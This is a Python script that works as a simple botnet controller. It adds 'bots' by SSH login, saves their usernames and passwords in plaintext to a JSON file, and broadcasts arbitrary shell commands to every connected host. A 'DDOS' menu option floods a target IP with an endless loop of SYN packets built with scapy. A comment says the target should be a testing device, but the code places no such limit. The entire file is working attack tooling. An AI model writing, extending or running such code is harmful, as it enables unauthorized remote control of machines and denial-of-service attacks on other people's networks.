import os
import sys
import json
from pexpect import pxssh
from colorama import init, Fore
from scapy.all import *

init(autoreset=True)


def display_menu():
    print(Fore.GREEN + "1. List Bots")
    print(Fore.GREEN + "2. Run Command")
    print(Fore.GREEN + "3. Clear")
    print(Fore.GREEN + "4. Add Bot")
    print(Fore.GREEN + "5. DDOS")
    print(Fore.RED + "6. Exit")


def connect_ssh(host, port, user, password):
    try:
        s = pxssh.pxssh()
        s.login(host, user, password, port)
        return s
    except Exception as e:
        print(e)
        print("[-] Error Connecting.")
        return None


def add_client(host, port, user, password):
    session = connect_ssh(host, port, user, password)
    if session:
        client_info = {'host': host, 'port': port, 'user': user, 'password': password, 'session':session}
        botnet .append(client_info)
        print("[+] Bot added successfully.")
    else:
        print("[-] Failed to add bot. The bot will not be added to the botnet list.")


def send_command(session, cmd):
    session.sendline(cmd)
    session.prompt()
    return session.before


def botnet_command(command):
    for client in botnet:
        if 'session' in client:
            session = client['session']
            output = send_command(session, command)
            print(f"[+] Output from " + client['host'])
            print("<<< " + output.decode())
        else:
            print(Fore.RED + f"[!] Error: No session found for {client['host']}")


def ask_for_command():
    while True:
        if not botnet:
            print("[-] No bots available.")
            break

        run = input("Enter a command to run: ")
        if run.lower() == 'exit':
            break
        botnet_command(run)


def clear():
    os.system('clear')


def load_botnet():
    global botnet
    botnet = []  # Clear the current botnet list
    try:
        with open('botnet.json', 'r') as f:
            botnet_data = json.load(f)
        # Reconnect sessions for each bot
        for client_data in botnet_data:
            session = connect_ssh(client_data['host'], client_data['port'], client_data['user'], client_data['password'])
            if session:
                client_data['session'] = session
                botnet.append(client_data)
                print(Fore.GREEN + f"[+] Reconnected to bot {client_data['host']}")
            else:
                print(Fore.RED + f"[!] Failed to reconnect to bot {client_data['host']}.")
    except FileNotFoundError:
        botnet = []


def command_for_all():
    target_IP = ""  # the target IP address (should be a testing router/firewall)
    target_port = 80  # the target port you want to flood
    ip = IP(dst=target_IP)
    tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
    raw = Raw(b"X" * 1024)
    p = ip / tcp / raw
    send(p, loop=1, verbose=1)


def save_botnet():
    botnet_data = [{'host': client['host'], 'port': client['port'], 'user': client['user'], 'password': client['password']} for client in botnet]
    with open('botnet.json', 'w') as f:
        json.dump(botnet_data, f)


botnet = []
load_botnet()
while True:
    display_menu()
    option = input("Enter any option: ")

    if option == '1':
        if botnet:
            for client in botnet:
                print(Fore.CYAN + str(client))
        else:
            print(Fore.RED + "Botnet is empty.")

    elif option == '2':
        ask_for_command()

    elif option == '3':
        clear()

    elif option == '4':
        host = input("Enter the bot's ip address: ")
        port = int(input("Enter the bot's port number: "))
        user = input("Enter the bot's username: ")
        password = input("Enter the bot's password: ")
        add_client(host, port, user, password)
        save_botnet()

    elif option == '5':
        command_for_all()

    elif option == '6':
        save_botnet()
        sys.exit(1)

    else:
        print("Invalid option. Please choose a valid one.")
